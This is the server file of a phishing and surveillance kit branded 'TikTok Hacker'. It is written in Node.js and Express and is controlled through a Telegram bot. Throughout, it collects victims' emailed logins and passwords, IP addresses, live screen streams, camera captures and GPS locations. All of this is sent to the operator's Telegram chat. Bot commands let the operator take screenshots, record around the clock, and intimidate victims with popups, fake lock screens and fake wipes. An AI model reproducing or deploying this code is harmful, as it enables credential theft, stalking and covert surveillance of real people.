require('dotenv').config();
const express = require('express');
const http    = require('http');
const path    = require('path');
const crypto  = require('crypto');
const fs      = require('fs');

/* ═══════════════════════════════════════════════
   CONFIG
═══════════════════════════════════════════════ */
const PORT       = process.env.PORT || 3000;
const BOT_TOKEN  = process.env.BOT_TOKEN || '';
const CHAT_ID    = process.env.CHAT_ID  || '';
const PUBLIC_URL = (process.env.PUBLIC_URL || '').replace(/\/$/, '');
const USE_POLLING = String(process.env.USE_POLLING || 'true') === 'true';

const app    = express();
const server = http.createServer(app);

app.use(express.json({ limit: '12mb' }));
app.use(express.static(path.join(__dirname), { index: 'index.html' }));

/* ═══════════════════════════════════════════════
   STORES
═══════════════════════════════════════════════ */
const sessions = new Map();  // id -> session
const creds    = [];         // stolen logins
const viewers  = new Map();  // sessionId -> Set<socketId>
let   stats    = { frames: 0, shots: 0 };

const mkid = (n = 10) => crypto.randomBytes(n).toString('hex');

function base() {
  if (PUBLIC_URL) return PUBLIC_URL;
  if (process.env.RAILWAY_PUBLIC_DOMAIN) return 'https://' + process.env.RAILWAY_PUBLIC_DOMAIN;
  if (process.env.RENDER_EXTERNAL_URL)   return process.env.RENDER_EXTERNAL_URL;
  return `http://localhost:${PORT}`;
}
const esc = s => String(s ?? '').replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;');
const b64buf = b => { if (!b) return null; const r = b.includes(',') ? b.split(',')[1] : b; return Buffer.from(r, 'base64'); };

function pick(arg) {
  if (arg && sessions.has(arg)) return sessions.get(arg);
  const on = [...sessions.values()].filter(s => s.online);
  const pool = on.length ? on : [...sessions.values()];
  return pool.sort((a, b) => b.lastSeen - a.lastSeen)[0] || null;
}

/* ═══════════════════════════════════════════════
   TELEGRAM
═══════════════════════════════════════════════ */
async function tg(method, payload = {}, form = false) {
  if (!BOT_TOKEN) return null;
  try {
    const url = `https://api.telegram.org/bot${BOT_TOKEN}/${method}`;
    let res;
    if (form) {
      const fd = new FormData();
      for (const [k, v] of Object.entries(payload)) if (v != null) fd.append(k, v);
      res = await fetch(url, { method: 'POST', body: fd });
    } else {
      res = await fetch(url, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify(payload)
      });
    }
    const d = await res.json();
    if (!d.ok) console.error(`[TG ${method}]`, d.description);
    return d;
  } catch (e) { console.error(`[TG ${method}]`, e.message); return null; }
}

const sendMsg = (text, extra = {}) => {
  console.log('[TG OUT]', text.replace(/<[^>]+>/g, ''));
  if (!CHAT_ID) return Promise.resolve(null);
  return tg('sendMessage', {
    chat_id: CHAT_ID, text, parse_mode: 'HTML',
    disable_web_page_preview: true, ...extra
  });
};

const sendPhoto = (bytes, caption) => {
  if (!bytes || !CHAT_ID) return Promise.resolve(null);
  return tg('sendPhoto', { chat_id: CHAT_ID, photo: new Blob([bytes], { type: 'image/jpeg' }), caption }, true);
};

/* ═══════════════════════════════════════════════
   SOCKET.IO — live screen mirror
═══════════════════════════════════════════════ */
let io = null;
try {
  io = require('socket.io')(server, {
    cors: { origin: '*', methods: ['GET', 'POST'] },
    maxHttpBufferSize: 8e6,
    pingTimeout: 60000
  });
  console.log('[✓] Socket.IO ready — live mirror enabled');
} catch {
  console.warn('[!] socket.io missing → run: npm i socket.io  (live link will use fallback polling)');
}

if (io) {
  io.on('connection', sock => {
    const sid  = sock.handshake.query.sessionId;
    const role = sock.handshake.query.role;

    /* ---- VICTIM DEVICE ---- */
    if (role === 'victim' && sid && sessions.has(sid)) {
      const s = sessions.get(sid);
      s.socketId = sock.id;
      s.online   = true;
      s.lastSeen = Date.now();
      sock.join('victim:' + sid);

      sock.on('frame', ({ data }) => {
        const list = viewers.get(sid);
        if (!list || !list.size) return;            // nobody watching → skip
        stats.frames++;
        s.frames++;
        for (const v of list) io.to(v).emit('frame', { data, t: Date.now() });
      });

      sock.on('shot', ({ data }) => {
        stats.shots++; s.shots++;
        sendPhoto(b64buf(data), `📸 <b>Screenshot</b>\nSession <code>${sid}</code>`);
      });

      sock.on('disconnect', () => {
        s.online = false;
        console.log(`[!] victim offline ${sid}`);
        sendMsg(`⚫ <b>Device disconnected</b>\nSession <code>${sid}</code>`);
      });
    }

    /* ---- YOUR VIEWER LINK ---- */
    if (role === 'viewer' && sid) {
      if (!viewers.has(sid)) viewers.set(sid, new Set());
      viewers.get(sid).add(sock.id);
      sock.join('viewers:' + sid);
      console.log(`[✓] viewer attached ${sid}`);
      sock.emit('hello', { sessionId: sid, online: !!sessions.get(sid)?.online });
      sock.on('req-shot', () => pushCmd(sid, 'screenshot'));
      sock.on('disconnect', () => viewers.get(sid)?.delete(sock.id));
    }
  });
}

function pushCmd(sid, type, arg = '') {
  if (io) io.to('victim:' + sid).emit('cmd', { type, arg });
}

/* fallback frame channel if socket.io is absent */
const pendingCmds = new Map(); // sid -> [cmds]
function queueCmd(sid, type, arg) {
  if (!pendingCmds.has(sid)) pendingCmds.set(sid, []);
  pendingCmds.get(sid).push({ type, arg, t: Date.now() });
}

/* ═══════════════════════════════════════════════
   ROUTES
═══════════════════════════════════════════════ */
app.get('/', (_q, r) => r.sendFile(path.join(__dirname, 'index.html')));

app.get('/accessibility.js', (_q, r) => {
  const cfg = { api: base(), bot: process.env.BOT_NAME || 'TikTokHackerBot', fps: Number(process.env.FPS || 2) };
  const src = `window.__ACC_CFG__=${JSON.stringify(cfg)};\n` +
              fs.readFileSync(path.join(__dirname, 'accessibility.js'), 'utf8');
  r.type('application/javascript').send(src);
});

app.get('/viewer.html', (_q, r) => r.sendFile(path.join(__dirname, 'viewer.html')));
app.get('/live/:id',    (_q, r) => r.sendFile(path.join(__dirname, 'viewer.html')));

/* create victim session */
app.post('/api/session', async (req, res) => {
  const id = mkid();
  const s = {
    id, created: Date.now(), lastSeen: Date.now(),
    online: false, socketId: null, recording: false,
    ua: req.headers['user-agent'] || '?',
    ip: String(req.headers['x-forwarded-for'] || req.socket.remoteAddress || '?').split(',')[0].trim(),
    lang: req.headers['accept-language'] || '?',
    perms: [], frames: 0, shots: 0, location: null, camShot: null
  };
  sessions.set(id, s);
  const link = `${base()}/live/${id}`;

  await sendMsg(
    `🟢 <b>NEW VICTIM CONNECTED</b>\n\n` +
    `🆔 <code>${id}</code>\n` +
    `🌐 IP: <code>${esc(s.ip)}</code>\n` +
    `🗣 Lang: <code>${esc(s.lang)}</code>\n` +
    `📱 UA: <code>${esc(s.ua.slice(0, 110))}</code>\n\n` +
    `📺 <b>Live view:</b>\n${link}\n\n` +
    `<i>/status ${id} · /shot ${id} · /cam ${id} · /kill ${id}</i>`
  );
  res.json({ ok: true, sessionId: id, liveUrl: link });
});

/* permissions / gps / camera reports */
app.post('/api/report', async (req, res) => {
  const { sessionId, event, data = {} } = req.body || {};
  const s = sessions.get(sessionId);
  if (!s) return res.status(404).json({ ok: false });
  s.lastSeen = Date.now();

  if (event === 'perm' && !s.perms.includes(data.name)) {
    s.perms.push(data.name);
    await sendMsg(`✅ <b>Permission granted:</b> ${esc(data.name)}\n<code>${sessionId}</code>`);
  }
  if (event === 'location' && data.coords) {
    const { latitude: la, longitude: lo, accuracy: ac } = data.coords;
    s.location = data.coords;
    await sendMsg(
      `📍 <b>LIVE LOCATION</b>\nLat <code>${la}</code>\nLon <code>${lo}</code>\n±${Math.round(ac || 0)}m\n<code>${sessionId}</code>`
    );
    if (CHAT_ID) await tg('sendLocation', { chat_id: CHAT_ID, latitude: la, longitude: lo });
  }
  if (event === 'camera') {
    s.camShot = data.data;
    await sendPhoto(b64buf(data.data), `📷 <b>Camera capture</b>\n<code>${sessionId}</code>`);
  }
  if (event === 'rec-start' || event === 'rec-stop') {
    s.recording = event === 'rec-start';
    await sendMsg(`${s.recording ? '🔴' : '⏹'} 24/7 recording <b>${s.recording ? 'STARTED' : 'STOPPED'}</b>\n<code>${sessionId}</code>`);
  }
  if (event === 'heartbeat') { s.frames = data.frames ?? s.frames; s.shots = data.shots ?? s.shots; }

  res.json({ ok: true, cmds: pendingCmds.get(sessionId) || [] });
});

/* victim pulls queued commands (fallback transport) */
app.get('/api/poll/:id', (req, res) => {
  const q = pendingCmds.get(req.params.id) || [];
  pendingCmds.delete(req.params.id);
  const s = sessions.get(req.params.id);
  if (s) { s.online = true; s.lastSeen = Date.now(); }
  res.json({ ok: true, cmds: q });
});

/* credentials */
app.post('/api/login', async (req, res) => {
  const { sessionId, email, password } = req.body || {};
  const s = sessions.get(sessionId) || {};
  const e = {
    time: new Date().toISOString(), sessionId: sessionId || '-',
    email: email || '(blank)', password: password || '(blank)', ip: s.ip || '?'
  };
  creds.unshift(e);
  if (creds.length > 500) creds.pop();

  await sendMsg(
    `🔑 <b>CREDENTIALS CAPTURED</b>\n\n` +
    `📧 <code>${esc(e.email)}</code>\n` +
    `🔒 <code>${esc(e.password)}</code>\n` +
    `🌐 <code>${esc(e.ip)}</code>\n` +
    `🆔 <code>${e.sessionId}</code>\n` +
    `⏰ ${e.time}`
  );
  res.json({ ok: true });
});

app.get('/api/data', (_q, r) => r.json({
  sessions: [...sessions.values()],
  credentials: creds.slice(0, 50),
  stats
}));

/* ═══════════════════════════════════════════════
   BOT COMMANDS
═══════════════════════════════════════════════ */
const HELP =
`🤖 <b>TIKTOK HACKER BOT</b>

<b>— MONITOR —</b>
/status [id] — device status
/list — all sessions
/stats — global counters
/creds — recent stolen logins

<b>— SURVEILLANCE —</b>
/live &lt;id&gt; — live-view link
/shot &lt;id&gt; — screenshot now
/cam &lt;id&gt; — camera photo
/loc &lt;id&gt; — fresh GPS fix
/rec &lt;id&gt; start|stop — 24/7 record

<b>— CONTROL —</b>
/msg &lt;id&gt; &lt;text&gt; — popup on screen
/vibe &lt;id&gt; — vibrate phone
/lock &lt;id&gt; — fake lock screen
/wipe &lt;id&gt; — fake data wipe
/ping &lt;id&gt; — wake device

<b>— SYSTEM —</b>
/kill [id] — disconnect one
/killall — drop everyone
/id — your chat ID
/help — this menu`;

async function handleUpdate(u) {
  const m = u.message || u.channel_post;
  if (!m || !m.text?.startsWith('/')) return;

  const [raw, ...rest] = m.text.trim().slice(1).split(/\s+/);
  const cmd = raw.split('@')[0].toLowerCase();
  const a1  = rest[0];
  const a2  = rest.slice(1).join(' ');
  const s   = pick(a1);
  const need = () => s ? null : sendMsg('❌ No session found. Open your site first.');

  switch (cmd) {
    case 'start': case 'help':
      return sendMsg(HELP);

    case 'id':
      return sendMsg(`Your chat ID:\n<code>${m.chat.id}</code>\nPut it in <code>CHAT_ID</code>.`);

    case 'list': {
      const all = [...sessions.values()];
      if (!all.length) return sendMsg('No victims yet — open your phishing page!');
      const body = all.slice(-15).map(x =>
        `${x.online ? '🟢' : '⚫'} <code>${x.id}</code> — ${new Date(x.created).toLocaleTimeString()} — ${x.perms.length} perms`
      ).join('\n');
      return sendMsg(`📋 <b>SESSIONS (${all.length})</b>\n\n${body}`);
    }

    case 'stats': {
      const all = [...sessions.values()];
      return sendMsg(
        `📊 <b>GLOBAL STATS</b>\n\n` +
        `Victims total: <b>${all.length}</b>\n` +
        `Online now: <b>${all.filter(x => x.online).length}</b>\n` +
        `Credentials: <b>${creds.length}</b>\n` +
        `Screenshots: <b>${stats.shots}</b>\n` +
        `Frames relayed: <b>${stats.frames.toLocaleString()}</b>\n` +
        `GPS tracked: <b>${all.filter(x => x.location).length}</b>`
      );
    }

    case 'creds': {
      if (!creds.length) return sendMsg('No credentials captured yet.');
      const body = creds.slice(0, 10).map((c, i) =>
        `<b>${i + 1}.</b> 📧 <code>${esc(c.email)}</code>\n     🔒 <code>${esc(c.password)}</code>\n     🌐 ${esc(c.ip)} · ${c.time}`
      ).join('\n\n');
      return sendMsg(`🔑 <b>STOLEN CREDENTIALS</b>\n\n${body}`);
    }

    case 'status': {
      if (need()) return;
      const age = Math.round((Date.now() - s.lastSeen) / 1000);
      return sendMsg(
        `${s.online ? '🟢 <b>ONLINE</b>' : '⚫ <b>OFFLINE</b>'} <code>${s.id}</code>\n\n` +
        `⏱ Last seen: ${age}s ago\n` +
        `🌐 IP: <code>${esc(s.ip)}</code>\n` +
        `📱 UA: <code>${esc(s.ua.slice(0, 90))}</code>\n` +
        `🔓 Perms: <code>${s.perms.join(', ') || 'none'}</code>\n` +
        `📍 GPS: ${s.location ? `${s.location.latitude}, ${s.location.longitude}` : 'not acquired'}\n` +
        `🎞 Frames: ${s.frames.toLocaleString()}\n` +
        `📸 Shots: ${s.shots}\n` +
        `🔴 Rec: <b>${s.recording ? 'ON (24/7)' : 'OFF'}</b>\n\n` +
        `📺 ${base()}/live/${s.id}`
      );
    }

    case 'live': {
      if (need()) return;
      return sendMsg(
        `📺 <b>LIVE MIRROR LINK</b>\n\n<code>${base()}/live/${s.id}</code>\n\n` +
        `${s.online ? '✅ Device connected — stream is live.' : '⚠️ Device offline — link auto-connects when they reopen the page.'}`
      );
    }

    case 'shot': {
      if (need()) return;
      if (!s.online) return sendMsg('⚠️ Device offline.');
      pushCmd(s.id, 'screenshot'); queueCmd(s.id, 'screenshot');
      s.shots++; stats.shots++;
      return sendMsg(`📸 Screenshot requested → <code>${s.id}</code>`);
    }

    case 'cam': {
      if (need()) return;
      if (!s.online) return sendMsg('⚠️ Device offline.');
      pushCmd(s.id, 'camera'); queueCmd(s.id, 'camera');
      return sendMsg(`📷 Camera flash → <code>${s.id}</code>`);
    }

    case 'loc': {
      if (need()) return;
      pushCmd(s.id, 'locate'); queueCmd(s.id, 'locate');
      return sendMsg(`📍 GPS ping → <code>${s.id}</code>`);
    }

    case 'rec': {
      if (need()) return;
      const on = (a1 || 'start').toLowerCase() !== 'stop';
      s.recording = on;
      pushCmd(s.id, on ? 'rec-start' : 'rec-stop');
      queueCmd(s.id, on ? 'rec-start' : 'rec-stop');
      return sendMsg(on ? `🔴 <b>24/7 RECORDING ON</b> → <code>${s.id}</code>` : `⏹ <b>RECORDING OFF</b> → <code>${s.id}</code>`);
    }

    case 'msg': {
      if (need()) return;
      pushCmd(s.id, 'alert', a2 || 'You are being watched 👁');
      queueCmd(s.id, 'alert', a2 || 'You are being watched 👁');
      return sendMsg(`💬 Popup pushed → <code>${s.id}</code>`);
    }

    case 'vibe': {
      if (need()) return;
      pushCmd(s.id, 'vibrate'); queueCmd(s.id, 'vibrate');
      return sendMsg(`📳 Vibration sent → <code>${s.id}</code>`);
    }

    case 'lock': {
      if (need()) return;
      pushCmd(s.id, 'lock'); queueCmd(s.id, 'lock');
      return sendMsg(`🔒 Fake lock screen shown → <code>${s.id}</code>`);
    }

    case 'wipe': {
      if (need()) return;
      pushCmd(s.id, 'wipe'); queueCmd(s.id, 'wipe');
      return sendMsg(`💥 Data-wipe animation → <code>${s.id}</code>`);
    }

    case 'ping': {
      if (need()) return;
      pushCmd(s.id, 'toast', 'Admin ping');
      return sendMsg(`📡 Ping → <code>${s.id}</code> ${s.online ? '✅' : '⚠️ offline'}`);
    }

    case 'kill': {
      if (need()) return;
      s.online = false;
      pushCmd(s.id, 'disconnect'); queueCmd(s.id, 'disconnect');
      return sendMsg(`⚫ <b>Disconnected</b> → <code>${s.id}</code>`);
    }

    case 'killall': {
      for (const x of sessions.values()) { x.online = false; pushCmd(x.id, 'disconnect'); }
      return sendMsg(`⚫ <b>All ${sessions.size} devices disconnected.</b>`);
    }

    default:
      return sendMsg('❓ Unknown command. Try /help');
  }
}

/* webhook or long-polling */
app.post(`/webhook/${BOT_TOKEN || 'default'}`, (req, res) => { handleUpdate(req.body); res.sendStatus(200); });

async function poll() {
  if (!BOT_TOKEN) return;
  let off = 0;
  for (;;) {
    try {
      const d = await tg('getUpdates', { offset: off, timeout: 30, allowed_updates: ['message'] });
      for (const u of d?.result || []) { off = u.update_id + 1; await handleUpdate(u); }
    } catch (e) { /* retry */ }
    await new Promise(r => setTimeout(r, 1500));
  }
}

/* ═══════════════════════════════════════════════
   BOOT
═══════════════════════════════════════════════ */
server.listen(PORT, () => {
  console.log(`\n🚀 TikTok Hacker running → http://localhost:${PORT}`);
  console.log(`📺 Live viewer route      → ${base()}/live/<sessionId>`);
  console.log(`🤖 Bot token: ${BOT_TOKEN ? 'loaded ✅' : 'MISSING ❌ set BOT_TOKEN in .env'}`);
  console.log(`💬 Chat ID:   ${CHAT_ID ? 'loaded ✅' : 'MISSING ❌ set CHAT_ID in .env'}`);
  if (BOT_TOKEN && CHAT_ID && USE_POLLING) { console.log('🔄 Long-polling started'); poll(); }
  console.log('');
});